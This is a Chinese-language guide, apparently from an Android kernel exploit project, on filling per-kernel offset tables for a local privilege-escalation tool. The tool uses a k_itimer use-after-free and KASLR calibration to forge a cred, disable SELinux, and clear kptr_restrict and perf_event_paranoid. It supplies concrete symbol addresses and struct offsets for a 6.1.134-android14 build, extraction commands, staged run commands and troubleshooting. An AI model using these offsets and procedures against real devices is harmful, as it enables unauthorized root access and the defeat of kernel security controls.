# 怎么填一张偏移表

这张表就是 `devices/<uname -r>/target.h`，一堆 `TARGET_*` 宏，编译时整份塞进 `struct profile`。填表只解决一个问题：**把「这台内核里的常量」写对**。

表里的值分五类，取法完全不同，混着填是大部分失败的来源：

| 类别 | 个数 | 是什么 | 唯一可靠来源 |
|---|---|---|---|
| 版本串 | 1 | `uname -r` | 直接抄 |
| 符号地址 | 9 | 全局变量在 vmlinux 里的静态地址 | `nm vmlinux` |
| 代码地址 | 3 | 某条 `bl kmem_cache_alloc` 的**返回地址** | `objdump -d vmlinux` |
| 结构偏移 | 16 | `struct` 成员的字节偏移、`sizeof` | `pahole` / BTF |
| 实测常量 | 1 | `PAGE_OFFSET` 的实际值 | 跑 `--lmap-only` 反解 |

合计 30 个宏。

所有地址都必须是**静态链接地址**（文件里那个值），运行时由 `slide_addr(link) = link + slide` 换算。从 `/proc/kallsyms` 直接抄来的运行时地址不能填，必须先减 slide。

---

## 1. 先看清要填什么

### 1.1 全部 30 个宏

| # | 宏 | 类别 | 不填会怎样 | 从哪拿 |
|---|---|---|---|---|
| 1 | `TARGET_RELEASE` | 字符串 | 必填，否则不校验内核版本 | `adb shell uname -r` 原样抄 |
| 2 | `TARGET_PAGE_OFFSET` | 实测常量 | 必填，PFN 全错，回填永远 miss | `--lmap-only`（见 §6） |
| 3 | `TARGET_TIMER_LINK` | 代码地址 | 必填，KASLR 校准直接失败 | `objdump`（见 §4.2） |
| 4 | `TARGET_CRED_LINK` | 代码地址 | 提权路径不可用 | `objdump`（见 §4.3） |
| 5 | `TARGET_SELINUX_LINK` | 符号地址 | 关不掉 SELinux | `nm`（见 §3.1） |
| 6 | `TARGET_TASK_ALLOC_LINK` | 代码地址 | 可填 0，只掉精度 | `objdump`（见 §4.4） |
| 7 | `TARGET_USER_NS` | 符号地址 | **不能填 0**，伪 cred 引用计数崩 | `nm init_user_ns` |
| 8 | `TARGET_ROOT_USER` | 符号地址 | **不能填 0** | `nm root_user` |
| 9 | `TARGET_GROUPS` | 符号地址 | **不能填 0** | `nm init_groups` |
| 10 | `TARGET_UCOUNTS` | 符号地址 | **不能填 0** | `nm init_ucounts` |
| 11 | `TARGET_KPTR_LINK` | 符号地址 | 填 0 = 不带，`--poke-kptr` 拒绝执行 | `nm kptr_restrict` |
| 12 | `TARGET_PARANOID_LINK` | 符号地址 | 填 0 = 不带 | `nm` + 向下 8 对齐（§3.3） |
| 13 | `TARGET_PANIC_LINK` | 符号地址 | 填 0 = 不带，试错期可能重启 | `nm panic_on_oops` |
| 14 | `TARGET_INIT_CRED_LINK` | 符号地址 | 填 0 即可（当前实现不使用） | `nm init_cred`，可省 |
| 15 | `TARGET_TASK_CRED` | 结构偏移 | 必填，找不到 `task->cred` | `pahole -C task_struct` |
| 16 | `TARGET_TASK_STRUCT_SIZE` | 结构尺寸 | 必填，泄漏 task 时全被尺寸过滤掉 | `pahole -C task_struct` 末行 |
| 17 | `TARGET_KITIMER_NODE` | 结构偏移 | 必填，UAF 节点定位全错 | `pahole -C k_itimer` |
| 18 | `TARGET_KITIMER_SIZE` | 结构尺寸 | 必填，raw trace 过滤键，漏了等于丢光记录 | `pahole -C k_itimer` 末行 |
| 19 | `TARGET_CRED_SIZE` | 结构尺寸 | 必填，伪 cred 放不下 | `pahole -C cred` 末行 |
| 20 | `TARGET_CRED_UID` | 结构偏移 | 必填，4/8 填错 = 提权永不成功 | `pahole -C cred` 看 `usage` 宽度 |
| 21–25 | `TARGET_CRED_CAP_INH/PERM/EFF/BSET/AMB` | 结构偏移 | 必填，提权后没有 cap | `pahole -C cred` |
| 26–30 | `TARGET_CRED_OFF_SECURITY/USER/USER_NS/UCOUNTS/GROUPS` | 结构偏移 | 必填，`put_cred()` 踩空 | `pahole -C cred` |

**两档目标**：

- 只想验证「表选对了 + 能关 SELinux」：`RELEASE`、`PAGE_OFFSET`、`TIMER_LINK`、`SELINUX_LINK`、`KITIMER_SIZE` 五个足够，其余填 0。
- 要走完整提权：30 个一个都不能缺。

### 1.2 一个都不能猜

这些值里有任何一个靠「差不多」「同系列应该一样」推出来，结果都是静默失败——不是崩溃，是回填 miss、循环 6 轮、报「提权失败」，你会以为是 exploit 本身有问题。所以下面每个值都给了可执行的取数命令。

---

## 2. 准备原材料

### 2.1 vmlinux（符号地址和代码地址只能从这里来）

必须是**未 strip 的 ELF**，且与设备上跑的**逐字节同一构建**。差一个编译选项，符号偏移就整体错位，slide 算出来能过校验但地址全错。

**三条来源，按可靠性排序**：

```sh
# ① GKI 预编译产物（最省事）
#    每个 release 的预编译目录里同时有 Image 和 vmlinux，
#    取 vmlinux（ELF，带符号）；Image 是 objcopy 出来的裸二进制，不能用
ls -l vmlinux  Image

# ② 自己按设备 build.config 编译
make ARCH=arm64 LLVM=1 O=out gki_defconfig
make ARCH=arm64 LLVM=1 O=out vmlinux        # 只要 vmlinux，不用 Image
# 产出 out/vmlinux（ELF，带 .symtab 和 DWARF/BTF）

# ③ 厂商放出的 symbol 包
tar xf symbols-<release>.tar.gz            # 里面是 vmlinux
```

**boot.img 解出来的 `kernel` 不是 vmlinux，不能 `nm`。** 那个文件是从 `arch/arm64/boot/Image` 来的裸二进制：ELF 头和 `.symtab` 在 `objcopy -O binary` 那一步就被丢掉了，`nm` 会直接报 `file format not recognized`。它只能用来核对版本串：

```sh
magiskboot unpack boot.img          # 得到 kernel（Image，lz4/gzip 压缩）
magiskboot decompress kernel k.raw  # 解压后仍是裸 Image
strings k.raw | grep -m1 'Linux version'   # 只能确认版本，拿不到地址
```

**必须做的一致性校验**（两条都过才算同一构建）：

```sh
# a) Linux version 整行必须一字不差（这行带 git 描述、编译器和构建时间）
strings vmlinux | grep -m1 'Linux version'
# Linux version 6.1.134-android14-11-o-g5b336363ebad (build-user@build-host) (clang ...) #1 SMP PREEMPT ...
adb shell 'cat /proc/version'
# 与上面逐字符相同（除主机名外）

# b) build-id 必须相同（可选，a 已足够严格）
readelf -n vmlinux | grep 'Build ID'            # 形如 Build ID: 3f2a...
adb shell cat /sys/kernel/notes > notes.bin     # 裸 ELF note 段，不是 ELF 文件
python3 -c "
import struct;d=open('notes.bin','rb').read();o=0
while o+12<=len(d):
    n,l,t=struct.unpack_from('<III',d,o);p=o+12
    if t==3 and d[p:p+n].rstrip(b'\0')==b'GNU': print(d[p+((n+3)//4*4):][:l].hex())
    o=p+((n+3)//4*4)+((l+3)//4*4)"
```

build-id 对不上就换一份 vmlinux，不要试图「差不多就行」。同一 KMI 下不同构建的符号偏移可以差出几 MB。

### 2.2 BTF（结构偏移，不必有 vmlinux 也能拿）

结构偏移只需要类型信息，设备自己就带着一份：

```sh
adb pull /sys/kernel/btf/vmlinux btf.bin       # 通常 1~8 MB
```

两种读法：

```sh
# 有 vmlinux（带 BTF 或 DWARF）时最省事
pahole -C cred vmlinux
pahole -C k_itimer vmlinux
pahole -C task_struct vmlinux | grep -E 'cred|/\* size'

# 只有裸 btf.bin 时，先转成文本
bpftool btf dump file btf.bin format raw | grep -A40 "STRUCT 'cred'"
```

`format raw` 里每个成员都带 `bit_offset`，**除以 8 就是字节偏移**；`struct` 末尾的 `size` 就是 `sizeof`。

> 裸 BTF 不含函数地址，所以 §3 的符号地址、§4 的代码地址只能从 vmlinux 来，别在这上面浪费时间。

### 2.3 /proc/kallsyms（可选的交叉核对）

```sh
adb shell 'cat /proc/kallsyms | grep -w selinux_enforcing'
```

只有在能读到非零地址时才有用（`kptr_restrict=1` 时非特权进程看到 0，`=2` 时谁都看到 0）。它给的是**运行时地址**，减掉本次 slide 才是表里要填的值。用途有限——真值还是以 vmlinux 为准，kallsyms 用来验证「符号名对不对、是否被内联掉」。

---

## 3. 取符号地址（9 个）

### 3.1 通用取法

```sh
nm -n vmlinux | grep -w ' selinux_enforcing$'
```

`nm -n` 按地址排序，输出三列：地址、段字母、符号名。

```
ffffffc00a25afd8 b selinux_enforcing
```

- 第一列 `ffffffc00a25afd8` 就是填进表里的值（十六进制，原样抄）。
- 段字母大小写不影响取地址，但能提示变量类型：`d/D` 已初始化数据、`b/B` 未初始化、`r/R` 只读、`T/t` 代码。`selinux_enforcing` 是 `b`，因为默认值在 `__init` 里写。
- 名字被编译器加了后缀（`.0`、`.isra.0`、`.constprop.0`）时，符号名会变成 `selinux_enforcing.0`，此时把 `grep -w` 去掉，用 `grep 'selinux_enforcing'` 看全部候选，选那个在 `.bss`/`.data` 的。

### 3.2 逐个符号

| 宏 | 命令 | 期望段 | 6.1.134 实测值 |
|---|---|---|---|
| `TARGET_SELINUX_LINK` | `nm vmlinux \| grep -w selinux_enforcing` | b/B | `0xffffffc00a25afd8` |
| `TARGET_USER_NS` | `nm vmlinux \| grep -w init_user_ns` | d/D | `0xffffffc00a030a70` |
| `TARGET_ROOT_USER` | `nm vmlinux \| grep -w root_user` | d/D | `0xffffffc00a030d00` |
| `TARGET_GROUPS` | `nm vmlinux \| grep -w init_groups` | d/D | `0xffffffc00a032020` |
| `TARGET_UCOUNTS` | `nm vmlinux \| grep -w init_ucounts` | d/D | `0xffffffc00a032588` |
| `TARGET_KPTR_LINK` | `nm vmlinux \| grep -w kptr_restrict` | d/D | `0xffffffc00a01d5f8` |
| `TARGET_PANIC_LINK` | `nm vmlinux \| grep -w panic_on_oops` | d/D | `0xffffffc00a02bfa8` |
| `TARGET_INIT_CRED_LINK` | `nm vmlinux \| grep -w init_cred` | d/D | `0xffffffc00a032028` |
| `TARGET_PARANOID_LINK` | 见 §3.3（要向下 8 对齐） | d/D | `0xffffffc00a00ba78` |

几个容易翻车的点：

- **`selinux_enforcing` 找不到**：6.6 之后 SELinux 状态被收进 `struct selinux_state`，符号变成 `selinux_state`，`enforcing` 是它的第一个字段。这时 `TARGET_SELINUX_LINK` 就填 `nm | grep -w selinux_state` 的地址（首字段偏移为 0）。
- **`panic_on_oops` 找不到**：极少见，说明内核根本没编这个 sysctl，填 0 即可，只是 `--poke-panic` 不可用。
- **`init_ucounts` 是 `EXPORT_SYMBOL` 的**，`nm` 一定有；若只有 `init_ucounts.0` 说明被私有化了，取带后缀的那个。

### 3.3 `PARANOID_LINK` 为什么要向下对齐

`sysctl_perf_event_paranoid` 是 `int`（4 字节），不保证 8 字节对齐。写原语一次写 8 字节，所以要把地址向下取整到 8：

```
PARANOID_LINK = addr(&sysctl_perf_event_paranoid) & ~7
```

6.1 上它落在 `0xffffffc00a00ba7c`，`& ~7` 得 `0xffffffc00a00ba78` —— 正好把前面 4 字节的 `sysctl_unprivileged_bpf_disabled` 一起清零。这两个 sysctl 都是「数值越大越严」，清 0 是放宽方向，不会破坏功能，所以合并写是安全的。

```sh
nm vmlinux | grep -E 'sysctl_perf_event_paranoid|sysctl_unprivileged_bpf_disabled'
# ffffffc00a00ba7c d sysctl_perf_event_paranoid   <- 取这个地址 & ~7
# ffffffc00a00ba78 d sysctl_unprivileged_bpf_disabled
```

### 3.4 如果手上只有运行时地址

用 `--kaslr-only` 拿到 slide 之后：

```
link = 运行时地址 - slide
```

再填进去。手算时全程用十六进制——HOCON 也接受十进制补码写法（`0xffffffc008585590` 写成 `-17043865200`），但换算错一位就会整段偏移，没必要冒这个险。

---

## 4. 取代码地址（3 个，最容易填错）

### 4.1 先说原理，否则一定填错

这三个地址都不是「函数地址」，而是**某次内存分配调用点的返回地址**：

内核 raw trace 记录 `kmem_cache_alloc` 的 `call_site` 时，填的是 `_RET_IP_`，也就是 `bl kmem_cache_alloc` 这条指令的**下一条指令地址**。

```
ffffffc008585588:  bl  ffffffc0081d6b40 <kmem_cache_alloc>
ffffffc00858558c:  ...                              <- 返回地址 = 这里？还是上一条？
```

两种编译器行为都真实存在：

- 不带 BTI：`bl` 下一条紧跟的是 `mov x1, x0` 之类的使用指令，返回地址就是它。
- 带 BTI（Android 6.1 起默认开）：`bl` 后面会插一条 `bti c`，返回地址可能是 `bti` 那条，也可能是再下一条。

所以**不要靠推算，用实测反查**：填一个候选值，跑 `--kaslr-only`，看 `site=` 是否等于 `TIMER_LINK + slide`；不相等就把候选值 ±4 再试。

### 4.2 `TIMER_LINK`：k_itimer 的分配点

分配 `k_itimer` 的函数是 `alloc_posix_timer()`，它被内联进 `do_timer_create()`，所以符号上看不到独立函数：

```sh
# ① 取函数地址（nm 输出是十六进制，补 0x 前缀）
ADDR=$(nm vmlinux | awk '$3=="do_timer_create"{print "0x"$1; exit}')
echo $ADDR        # 形如 0xffffffc0085854e8

# ② 反汇编这个函数，找分配 k_itimer 的那次调用
llvm-objdump -d --start-address=$ADDR --stop-address=$((ADDR+0x300)) vmlinux \
  | grep -B4 -A3 'kmem_cache_alloc'
```

输出形如（地址是这台机器的示意，你的一定不同）：

```
ffffffc0085854e8 <do_timer_create>:          <- 起始地址来自上一步 nm 的输出
    ...
ffffffc008585588:  bl  0xffffffc0081d6b40 <kmem_cache_alloc>
ffffffc00858558c:  bti c
ffffffc008585590:  mov x19, x0               <- 返回地址在这里
```

`0xffffffc008585590 - 0xffffffc0085854e8 = 0xA8`，对上 6.1 表里注释的 `do_timer_create+0xA8`。这个 `+0xA8` 是结果不是输入——别去源码里找 0xA8，它由编译器决定。

**取哪一条**：`bl` 之后的**第二条**（跳过 `bti c`）。若反汇编里 `bl` 后面没有 `bti`，就取紧跟的那条。

```sh
# ③ 验证：跑起来看到的 site 必须等于 TIMER_LINK + slide
adb shell /data/local/tmp/98260 --kaslr-only
# [calib_a] site=0xffffffc0xxxxxxxx count=... slide=0x... 
```

`site - slide` 必须精确等于你填的值，一个字节都不能差。不等就说明取错了位置（常见错法：填了 `bl` 那条指令自己的地址，或者填了函数入口）。

### 4.3 `CRED_LINK`：cred 的分配点

分配 `struct cred` 的位置在 `prepare_creds()`：

```sh
ADDR=$(nm vmlinux | awk '$3=="prepare_creds"{print "0x"$1; exit}')
llvm-objdump -d --start-address=$ADDR --stop-address=$((ADDR+0x400)) vmlinux \
  | grep -B6 -A3 'kmem_cache_alloc'
```

`kmem_cache_alloc(cred_jar, GFP_KERNEL)` 编译成先 `adrp/ldr` 把 `cred_jar` 装进 `x0`，再 `bl kmem_cache_alloc`。`grep` 只按 `kmem_cache_alloc` 找，因为反汇编里数据符号不一定带名字注释；`prepare_creds` 里这种调用通常只有一处。

这里有个额外的坑：**反汇编值常常比实测值大 4**。6.1 上 `bl` 下一条是 `...694`，但 `--cred-only` 的 `by_site` 只在 `...690` 命中。原因是 `prepare_creds` 里这条 `bl` 前面还有一次相邻调用，raw trace 记录的是前一次的返回地址。判断办法只有一个：跑起来看 `by_site`。

```sh
adb shell /data/local/tmp/98260 --cred-only --slide 0x...
# [cred] raw=... by_site=12(needle=0xffffffc008046690) by_pid=0 by_any=12
```

`by_site` 必须大于 0。若 `by_site=0` 而 `by_pid` 有值，把表里的值减 4 再重编——`needle=` 那串就是程序实际在找的 `CRED_LINK + slide`，拿它和 `--kaslr-only` 打印的 slide 相减，能直接看出你填的值与真实值差多少。

### 4.4 `TASK_ALLOC_LINK`：task_struct 的分配点

在 `copy_process()` 里，`dup_task_struct()` 内联后就是一次 `kmem_cache_alloc(...)`：

```sh
nm vmlinux | grep -w copy_process
llvm-objdump -d vmlinux | sed -n '/<copy_process>:/,/^$/p' | grep -B3 -A2 'kmem_cache_alloc'
```

6.x 里 slab 指针可能叫 `task_struct_cachep`，也可能被 `alloc_task_struct_node()` 包了一层，所以按 `kmem_cache_alloc` 找比按符号名找可靠。取 `bl` 之后那条的地址，规则同 §4.1。

这个值**可以填 0**：填 0 时泄漏 task 走「尺寸窗口兜底」——`sizeof(task_struct) .. sizeof+0x400`，精度低一点但仍能用。所以它排在最后做。

---

## 5. 取结构偏移（16 个）

### 5.1 cred 的布局（12 个值全在这）

```sh
pahole -C cred vmlinux
```

6.1.134 的实际输出（你的内核数字会不同，按输出填）：

```
struct cred {
        atomic_t                   usage;                 /*     0     4 */
        kuid_t                     uid;                   /*     4     4 */
        kgid_t                     gid;                   /*     8     4 */
        kuid_t                     suid;                  /*    12     4 */
        kgid_t                     sgid;                  /*    16     4 */
        kuid_t                     euid;                  /*    20     4 */
        kgid_t                     egid;                  /*    24     4 */
        kuid_t                     fsuid;                 /*    28     4 */
        kgid_t                     fsgid;                 /*    32     4 */
        unsigned int               securebits;            /*    36     4 */
        kernel_cap_t               cap_inheritable;       /*    40     8 */
        kernel_cap_t               cap_permitted;         /*    48     8 */
        kernel_cap_t               cap_effective;         /*    56     8 */
        kernel_cap_t               cap_bset;              /*    64     8 */
        kernel_cap_t               cap_ambient;           /*    72     8 */
        ...
        void *                     security;              /*   120     8 */
        struct user_struct *       user;                  /*   128     8 */
        struct user_namespace *    user_ns;               /*   136     8 */
        struct ucounts *           ucounts;               /*   144     8 */
        struct group_info *        group_info;            /*   152     8 */
        /* size: 176, cachelines: 3 */
};
```

映射关系：

| 宏 | 取哪一行 | 6.1.134 | 6.6.118 |
|---|---|---|---|
| `TARGET_CRED_SIZE` | 末行 `size:` | 176 | 184 |
| `TARGET_CRED_UID` | `uid` 那一行的第三列 | 4 | 8 |
| `TARGET_CRED_CAP_INH` | `cap_inheritable` | 40 | 48 |
| `TARGET_CRED_CAP_PERM` | `cap_permitted` | 48 | 56 |
| `TARGET_CRED_CAP_EFF` | `cap_effective` | 56 | 64 |
| `TARGET_CRED_CAP_BSET` | `cap_bset` | 64 | 72 |
| `TARGET_CRED_CAP_AMB` | `cap_ambient` | 72 | 80 |
| `TARGET_CRED_OFF_SECURITY` | `security` | 120 | 128 |
| `TARGET_CRED_OFF_USER` | `user` | 128 | 136 |
| `TARGET_CRED_OFF_USER_NS` | `user_ns` | 136 | 144 |
| `TARGET_CRED_OFF_UCOUNTS` | `ucounts` | 144 | 152 |
| `TARGET_CRED_OFF_GROUPS` | `group_info` | 152 | 160 |

右列只是参照，用来判断「我读出来的数字像不像」；真正要填的是你自己 `pahole` 的输出。整套往后挪 8 字节，就是因为 6.6 把 `usage` 换成了 8 字节的 `atomic_long_t`。

**`CRED_UID` 的 4 和 8 是两个世界**。它等于 `usage` 字段的宽度：

- `atomic_t usage` → 4 字节，`uid` 在偏移 4（6.1 / android14 系列）
- `atomic_long_t usage` → 8 字节，`uid` 在偏移 8（6.6 / android15 系列）

填错不会崩，只是写永远落不到 uid 上：`--cred-only` 循环 6 轮，每轮都打印 `still uid=2000 euid=2000`。判 `usage` 宽度看 `pahole` 里 `usage` 那行第三列是 4 还是 8，别按 release 版本猜。

### 5.2 k_itimer（2 个值）

```sh
pahole -C k_itimer vmlinux
```

```
struct k_itimer {
        ...
        union {
                struct {
                        struct timerqueue_node node;     /*   120    .. */   <- 这一行
                        ...
                } real;
                ...
        } it;
        ...
        /* size: 264, cachelines: 5 */
};
```

- `TARGET_KITIMER_NODE`：`struct timerqueue_node node` 那一行的偏移，6.1 是 120（`0x78`）。它取决于前面那串 `it_id`、`it_overrun`、`kclock`、`it_sigev` 的大小，换 KMI 会变，不要跨版本照抄。
- `TARGET_KITIMER_SIZE`：末行 `size:`，6.1 是 264（`0x108`）。

两张现成的表在这两项上恰好相同（都是 `0x78` / `0x108`），但这是巧合，不是规律——换内核必须自己 `pahole` 一遍。

`KITIMER_SIZE` 是 raw trace 的**第一道过滤键**：记录里的 `req` 字段必须等于它，不等就整条丢弃。填错的症状是「raw trace 有数据，但 `n_scan=0`」。

### 5.3 task_struct（2 个值）

```sh
pahole -C task_struct vmlinux | grep -E ' cred;|/\* size:'
```

```
        const struct cred *        cred;                /*  2104     8 */
        /* size: 4800, cachelines: 75 */
```

- `TARGET_TASK_CRED` = 2104 → 填 `0x838`
- `TARGET_TASK_STRUCT_SIZE` = 4800 → 填 `0x12c0`。厂商会追加字段，代码允许 `[size, size+0x400]` 的窗口，所以填 BTF 的裸 `sizeof` 就够，不用精确到厂商追加后的值。

### 5.4 改用 BTF 时

```sh
bpftool btf dump file btf.bin format raw | grep -A40 "STRUCT 'cred'"
# 输出形如：
#   [123] STRUCT 'cred' size=176 vlen=26
#         'usage' type_id=45 bits_offset=0
#         'uid'   type_id=46 bits_offset=32      <- 32 bit = 4 字节
```

`bits_offset` 除以 8 就是字节偏移，`size=` 在首行。字段顺序与 `pahole` 输出一一对应，照搬即可。

---

## 6. `PAGE_OFFSET`：唯一一个不能从 vmlinux 拿的值

### 6.1 它到底是什么

代码里它的作用是换算物理页帧：

```c
static uint64_t object_pfn(uint64_t ptr)
{ return ((ptr & ~0xfff) - P.page_offset) >> 12; }
```

所以它必须是「**物理地址 0 对应的内核虚拟地址**」。arm64 上 `__va(x) = x - memstart_addr + PAGE_OFFSET`，`memstart_addr` 由 bootloader 给，各家不同，所以真正要填的值不是任何一个固定常量。

这台 6.1.134 上是 `0xffffff7fc0000000`，和常见 GKI 的 `0xffffffc000000000` 差了 256 GB —— 这个差距不可能靠套公式推出来，`nm` 里也没有这个符号（它是 boot 时算出来的）。**只能实测，或者用 dmesg 里现成的两个数推。**

### 6.1.1 不实测也能交叉验算

4K 页内核的直接映射恒从 `0xffffff8000000000` 起（低 1GB 是空洞），`dmesg` 在 oops 时会打出 `PHYS_OFFSET: 0x...`（就是 `memstart_addr`），于是：

```
page_offset = 0xffffff8000000000 - PHYS_OFFSET
            = 0xffffff8000000000 - 0x40000000      # 本机实测 PHYS_OFFSET
            = 0xffffff7fc0000000
```

工具现在会在用表默认值 / `--page-offset` 时打一行：

```
[stage] page_offset=0xffffff7fc0000000（表默认）隐含 PHYS_OFFSET=0x40000000；…
```

**拿这一行的 `隐含 PHYS_OFFSET` 跟 dmesg 的 `PHYS_OFFSET:` 对**，不一致就是表的基址错了。这个错非常阴：PFN 换算整体平移，写原语照样「命中」，只是命中的是别人 1GB 以外的物理页，症状是 `uid` 永远不清零，不报任何错。

### 6.2 唯一正确取法：实测反解

```sh
# 会先跑校准 A 拿 slide，再跑校准 B
adb shell /data/local/tmp/98260 --lmap-only
# [calib_a] site=0xffffffc0xxxxxxxx count=... slide=0x...
# [leak] page_offset=0xffffff7fc0000000（实测）
# [leak] 完整利用时可用：--slide 0x... --page-offset 0xffffff7fc0000000
```

只认带「（实测）」的那行，把它原样填进 `TARGET_PAGE_OFFSET`。若打印的是「校准 B 未命中，退回画像默认值」，那是表里原有的值，不是你设备的值，别抄。

想看扫描细节（候选数、每个 base 的 score）加 `-v`：

```sh
adb shell /data/local/tmp/98260 --lmap-only -v | grep calib_b
# [v1] [calib_b] 扫描 0xffffff7e00000000..0xffffff8c00000000 步长=0x200000 候选=N 最佳 base=0xffffff7fc0000000 score=.../...
```

原理：同一时间窗里同时采两批数据——`mm_page_alloc(order=1)` 的物理 PFN 集合，和 `k_itimer` 的虚拟地址集合。扫描候选基址 `L`，能让 `(ptr - L) >> 12` 大量落进 PFN 集合的那个 `L` 就是答案。

### 6.3 反解不出来怎么办

`--lmap-only` 输出 `无基址命中，退回画像默认值`，说明真实基址落在扫描窗口外。窗口写死在源码：

```c
#define SCAN_START UINT64_C(0xffffff7e00000000)
#define LMAP_END   UINT64_C(0xffffff8c00000000)
#define SCAN_STEP  UINT64_C(0x200000)
```

把 `SCAN_START` / `LMAP_END` 改成覆盖你设备 VA 布局的区间再重编。判断区间的方法：`k_itimer` 地址（`--kaslr-only` 旁边那行 `alloc=`）一定在线性映射里，取它的高 32 位往上凑一个 1 GB 粒度够用的窗口。

---

## 7. 填完怎么验

按顺序，每步都能单独停，哪步断了就回去改对应字段：

```sh
make devices=<前缀> payload
adb push build/98260 /data/local/tmp/98260

# ① 表选对了没
adb shell /data/local/tmp/98260 --dump-config
#   应打印 [profile] target = <你的 release>。这条打印的是编译进去的表，不是设备的值。

# ② TIMER_LINK 对不对（关键闸门）
adb shell /data/local/tmp/98260 --kaslr-only
#   site= 必须非 0，且 site - slide == TIMER_LINK。不对就回 §4.2。

# ③ PAGE_OFFSET 对不对
adb shell /data/local/tmp/98260 --lmap-only --slide 0x<上一步的>
#   应打印 (实测)；打印「未命中，退回画像默认值」就是基址错了。

# ④ CRED_LINK / CRED_SIZE 对不对
adb shell /data/local/tmp/98260 --cred-only --slide 0x...
#   by_site 必须 > 0；只有 by_pid 时把 CRED_LINK 减 4 重编。

# ⑤ 全量跑
adb shell /data/local/tmp/98260 --slide 0x... --page-offset 0x...
```

第 ② 步不过，后面全部不用试——`TIMER_LINK` 是整条链的地基。

---

## 8. 常见坑

- **`nm` 报 `file format not recognized`**：拿的是 boot.img 解出的 `Image`，不是 vmlinux。Image 没有符号表。
- **vmlinux 版本对但符号全错**：release 串一样、build-id 不同，属于同版本不同构建。校准 A 会算出一个「看起来合理」但错误的 slide，症状是后面所有阶段莫名失败。
- **`CRED_LINK` 差 4**：反汇编与实测的常规偏差，别怀疑自己看错汇编，直接 `--cred-only` 试两个值。
- **`CRED_UID` 按版本猜**：6.1 是 4、6.6 是 8，但要看 `usage` 是 `atomic_t` 还是 `atomic_long_t`，别按 release 号推。
- **`KITIMER_SIZE` 填成 `0x100`**：某些内核 `k_itimer` 是 256 字节，但那不是你这台。填错的症状是 raw trace 有记录、`n_scan=0`。
- **`PARANOID_LINK` 忘了 `& ~7`**：写 8 字节会踩到相邻 4 字节的无关变量，可能把调度参数清掉。
- **`SELINUX_LINK` 自己减 7**：写原语内部会减，表里填变量地址本身。
- **抄 kallsyms 的运行时地址**：kallsyms 是 `link + slide`，直接填进去等于多加一次 slide。
- **目录名与 `uname -r` 不一致**：启动直接拒跑，这不是 bug。厂商改过 release 串但确实是同 KMI 时，用 `--force-release` 压过校验。

---

## 9. 不想建表？HOCON 现场覆盖

```sh
adb push release.conf /data/local/tmp/
adb shell /data/local/tmp/98260 --profile /data/local/tmp/release.conf
```

格式是 `key = value`，一行一个，十六进制要带 `0x`（不带会被当十进制）。键名是 `struct profile` 的字段名，也就是 `TARGET_` 前缀去掉、全小写：

```
release          = "6.1.134-android14-11-o-g5b336363ebad"
page_offset      = 0xffffff7fc0000000
timer_link       = 0xffffffc008585590
cred_link        = 0xffffffc008046690
selinux_link     = 0xffffffc00a25afd8
task_alloc_link  = 0xffffffc0083c7780
user_ns          = 0xffffffc00a030a70
root_user        = 0xffffffc00a030d00
groups           = 0xffffffc00a032020
ucounts          = 0xffffffc00a032588
kptr_link        = 0xffffffc00a01d5f8
paranoid_link    = 0xffffffc00a00ba78
panic_link       = 0xffffffc00a02bfa8
task_cred        = 0x838
task_struct_size = 4800
kitimer_node     = 0x78
kitimer_size     = 264
cred_size        = 176
cred_uid         = 4
cred_cap_inh     = 40
cred_cap_perm    = 48
cred_cap_eff     = 56
cred_cap_bset    = 64
cred_cap_amb     = 72
cred_off_security = 120
cred_off_user     = 128
cred_off_user_ns  = 136
cred_off_ucounts  = 144
cred_off_groups   = 152
```

另外这几个 kallsyms 风格的名字也认，省得你换算：

| 可写 | 等价于 |
|---|---|
| `cred_cap_inheritable` / `permitted` / `effective` / `ambient` | `cred_cap_inh` / `perm` / `eff` / `amb` |
| `cred_security` / `cred_user` / `cred_user_ns` / `cred_ucounts` / `cred_groups` | 对应的 `cred_off_*` |
| `kptr_restrict` | `kptr_link` |
| `perf_event_paranoid` / `sysctl_perf_event_paranoid` | `paranoid_link` |
| `panic_on_oops` | `panic_link` |

至少要能应用 20 个字段才算加载成功（不够直接返回失败，避免半张表跑起来）。`cred_link` 会与 `timer_link` 比对高 32 位——两者都是内核 `.text` 里的返回地址，必然同段；不同就判定写错，回退编译进来那份表并告警。

这条路适合调表阶段快速试值，长期还是建 `devices/` 目录：编译期绑定的表会在启动时做 release 校验，HOCON 不会。
